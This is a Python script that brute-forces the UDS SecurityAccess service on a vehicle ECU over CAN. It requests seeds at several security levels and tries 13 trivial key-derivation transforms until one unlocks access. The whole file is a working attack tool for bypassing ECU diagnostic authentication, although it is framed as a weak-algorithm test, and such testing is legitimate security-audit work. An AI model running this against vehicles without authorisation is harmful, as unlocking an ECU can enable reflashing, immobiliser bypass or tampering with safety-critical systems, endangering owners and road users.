#!/usr/bin/env python3
# security_access_bruteforce.py
# Tests UDS SecurityAccess service for weak key derivation algorithms

import sys
import time
import os
import argparse
from udsoncan.client import Client
from udsoncan import services, Request
from udsoncan.services import DiagnosticSessionControl
from udsoncan.exceptions import NegativeResponseException, TimeoutException

from utils.connection_utils import get_connection

TXID = 0x18E06289
RXID = 0x18E06281

SECURITY_LEVELS = [1, 2, 3, 4, 5]  # level 1 = 0x01/0x02, level 2 = 0x03/0x04, etc


def key_zero(seed):
    """all zeros"""
    return bytes([0x00] * len(seed))


def key_ones(seed):
    """all ones"""
    return bytes([0xFF] * len(seed))


def key_same(seed):
    """key equals seed"""
    return seed


def key_xor_ff(seed):
    """xor with 0xFF"""
    return bytes([b ^ 0xFF for b in seed])


def key_xor_aa(seed):
    """xor with 0xAA"""
    return bytes([b ^ 0xAA for b in seed])


def key_xor_55(seed):
    """xor with 0x55"""
    return bytes([b ^ 0x55 for b in seed])


def key_reverse(seed):
    """reverse bytes"""
    return bytes(reversed(seed))


def key_shift_left(seed):
    """shift left by 1"""
    return bytes([(b << 1) & 0xFF for b in seed])


def key_shift_right(seed):
    """shift right by 1"""
    return bytes([b >> 1 for b in seed])


def key_add_one(seed):
    """add 1 to each byte"""
    return bytes([(b + 1) & 0xFF for b in seed])


def key_sub_one(seed):
    """subtract 1 from each byte"""
    return bytes([(b - 1) & 0xFF for b in seed])


def key_xor_index(seed):
    """xor with index"""
    return bytes([seed[i] ^ i for i in range(len(seed))])


def key_swap_pairs(seed):
    """swap byte pairs"""
    result = bytearray(seed)
    for i in range(0, len(result) - 1, 2):
        result[i], result[i + 1] = result[i + 1], result[i]
    return bytes(result)


ALGORITHMS = [
    ("all_zeros", key_zero),
    ("all_ones", key_ones),
    ("same_as_seed", key_same),
    ("xor_ff", key_xor_ff),
    ("xor_aa", key_xor_aa),
    ("xor_55", key_xor_55),
    ("reverse", key_reverse),
    ("shift_left", key_shift_left),
    ("shift_right", key_shift_right),
    ("add_one", key_add_one),
    ("sub_one", key_sub_one),
    ("xor_index", key_xor_index),
    ("swap_pairs", key_swap_pairs),
]


def get_seed_direct(client, subfunction):
    """request seed using subfunction"""
    try:
        req = Request(services.SecurityAccess, subfunction=subfunction)
        resp = client.send_request(req)
        
        if resp.positive:
            data = resp.data or b""
            if len(data) < 2:
                return None
            seed = data[1:]  # skip subfunction echo
            print(f"  [+] Seed for 0x{subfunction:02X}: {seed.hex()}")
            return seed
        else:
            print(f"  [-] Negative: {resp.code_name}")
            return None
            
    except NegativeResponseException as e:
        print(f"  [-] NRC: {e.response.code_name}")
        return None
    except TimeoutException:
        print(f"  [-] Timeout")
        return None
    except Exception as e:
        print(f"  [-] Error: {e}")
        return None


def get_seed_level(client, level):
    """request seed for security level"""
    try:
        req = services.SecurityAccess.make_request(
            mode=services.SecurityAccess.Mode.RequestSeed,
            level=level
        )
        resp = client.send_request(req)
        
        if resp.positive:
            seed = resp.service_data.seed
            print(f"  [+] Seed level {level}: {seed.hex()}")
            return seed
        else:
            print(f"  [-] Negative: {resp.code_name}")
            return None
            
    except NegativeResponseException as e:
        print(f"  [-] NRC: {e.response.code_name}")
        return None
    except TimeoutException:
        print(f"  [-] Timeout")
        return None
    except Exception as e:
        print(f"  [-] Error: {e}")
        return None


def send_key_direct(client, subfunction, key):
    """send key using subfunction"""
    try:
        req = Request(services.SecurityAccess, subfunction=subfunction, data=key)
        resp = client.send_request(req)
        return resp.positive
    except:
        return False


def send_key_level(client, level, key):
    """send key for security level"""
    try:
        req = services.SecurityAccess.make_request(
            mode=services.SecurityAccess.Mode.SendKey,
            level=level,
            key=key
        )
        resp = client.send_request(req)
        return resp.positive
    except:
        return False


def change_session(client, session_id=0x03):
    """switch diagnostic session"""
    try:
        req = Request(DiagnosticSessionControl, subfunction=session_id)
        resp = client.send_request(req)
        return resp.positive
    except:
        return False


def test_subfunction(client, seed_subfn, key_subfn, label):
    """test all algorithms for a subfunction pair"""
    print(f"\n[*] Testing {label} (seed: 0x{seed_subfn:02X}, key: 0x{key_subfn:02X})...")
    
    seed = get_seed_direct(client, seed_subfn)
    if seed is None:
        print(f"  [!] No seed for {label}, skipping")
        return False
    
    print(f"  [*] Seed length: {len(seed)} bytes, testing {len(ALGORITHMS)} algorithms...")
    
    for algo_name, algo_func in ALGORITHMS:
        key = algo_func(seed)
        key_preview = key.hex()[:32] + "..." if len(key.hex()) > 32 else key.hex()
        print(f"    - {algo_name:15s} (key: {key_preview}) ", end="", flush=True)
        
        time.sleep(0.1)  # small delay
        
        if send_key_direct(client, key_subfn, key):
            print(">>> SUCCESS! <<<")
            print(f"\n[!!!] WEAK ALGORITHM FOUND!")
            print(f"      {label}")
            print(f"      Algorithm: {algo_name}")
            print(f"      Seed: {seed.hex()}")
            print(f"      Key: {key.hex()}")
            return True
        else:
            print("fail")
    
    print(f"  [-] No weak algorithm for {label}")
    return False


def test_level(client, level):
    """test all algorithms for one security level"""
    print(f"\n[*] Testing security level {level}...")
    
    seed = get_seed_level(client, level)
    if seed is None:
        print(f"  [!] No seed for level {level}, skipping")
        return False
    
    print(f"  [*] Seed length: {len(seed)} bytes, testing {len(ALGORITHMS)} algorithms...")
    
    for algo_name, algo_func in ALGORITHMS:
        key = algo_func(seed)
        key_preview = key.hex()[:32] + "..." if len(key.hex()) > 32 else key.hex()
        print(f"    - {algo_name:15s} (key: {key_preview}) ", end="", flush=True)
        
        time.sleep(0.1)
        
        if send_key_level(client, level, key):
            print(">>> SUCCESS! <<<")
            print(f"\n[!!!] WEAK ALGORITHM FOUND!")
            print(f"      Level: {level}")
            print(f"      Algorithm: {algo_name}")
            print(f"      Seed: {seed.hex()}")
            print(f"      Key: {key.hex()}")
            return True
        else:
            print("fail")
    
    print(f"  [-] No weak algorithm for level {level}")
    return False


def main():
    parser = argparse.ArgumentParser(description="Bruteforce UDS SecurityAccess for weak algorithms")
    parser.add_argument("--channel", default="can0", help="CAN interface (default: can0)")
    parser.add_argument("--tx", type=lambda x: int(x, 16), default=TXID, help="TX CAN ID (hex)")
    parser.add_argument("--rx", type=lambda x: int(x, 16), default=RXID, help="RX CAN ID (hex)")
    args = parser.parse_args()
    
    print("=" * 60)
    print("UDS SecurityAccess Bruteforcer")
    print("=" * 60)
    print(f"Channel: {args.channel}")
    print(f"TX ID: 0x{args.tx:08X}")
    print(f"RX ID: 0x{args.rx:08X}")
    print(f"Testing {len(ALGORITHMS)} weak algorithms")
    print("=" * 60)
    
    try:
        conn, bus, stack = get_connection(
            channel=args.channel,
            txid=args.tx,
            rxid=args.rx,
            fd=True
        )
        print("[+] Connected to ECU")
    except Exception as e:
        print(f"[!] Connection failed: {e}")
        print(f"    Make sure {args.channel} is up:")
        print(f"    sudo ip link set {args.channel} up type can bitrate 500000 dbitrate 2000000 fd on")
        return
    
    client = Client(
        conn,
        request_timeout=3,
        config={
            'p2_timeout': 200,
            'p2_star_timeout': 1000,
            'security_algo': None
        }
    )
    
    try:
        with client:
            found_any = False
            
            print("\n[*] Switching to extended diagnostic session (0x03)...")
            if change_session(client, 0x03):
                print("[+] Session 0x03 active")
            else:
                print("[!] Session switch failed, continuing anyway...")
            time.sleep(0.3)
            
            print("\n[*] Testing subfunction 0x11/0x12...")
            if test_subfunction(client, 0x11, 0x12, "0x11/0x12"):
                found_any = True
            
            time.sleep(0.5)
            
            print("\n[*] Testing level-based approach...")
            for level in SECURITY_LEVELS:
                if test_level(client, level):
                    found_any = True
                time.sleep(0.5)
            
            print("\n[*] Testing other common subfunctions...")
            other_pairs = [
                (0x01, 0x02, "level 1 (0x01/0x02)"),
                (0x03, 0x04, "level 2 (0x03/0x04)"),
                (0x05, 0x06, "level 3 (0x05/0x06)"),
            ]
            for seed_subfn, key_subfn, label in other_pairs:
                if test_subfunction(client, seed_subfn, key_subfn, label):
                    found_any = True
                time.sleep(0.5)
            
            print("\n" + "=" * 60)
            if found_any:
                print("[!] Found weak algorithm(s)!")
            else:
                print("[-] No weak algorithms found")
            print("=" * 60)
    
    except KeyboardInterrupt:
        print("\n[!] Interrupted")
    except Exception as e:
        print(f"\n[!] Error: {e}")
        import traceback
        traceback.print_exc()
    finally:
        try:
            stack.stop()
        except:
            pass
        try:
            bus.shutdown()
        except:
            pass


if __name__ == "__main__":
    main()
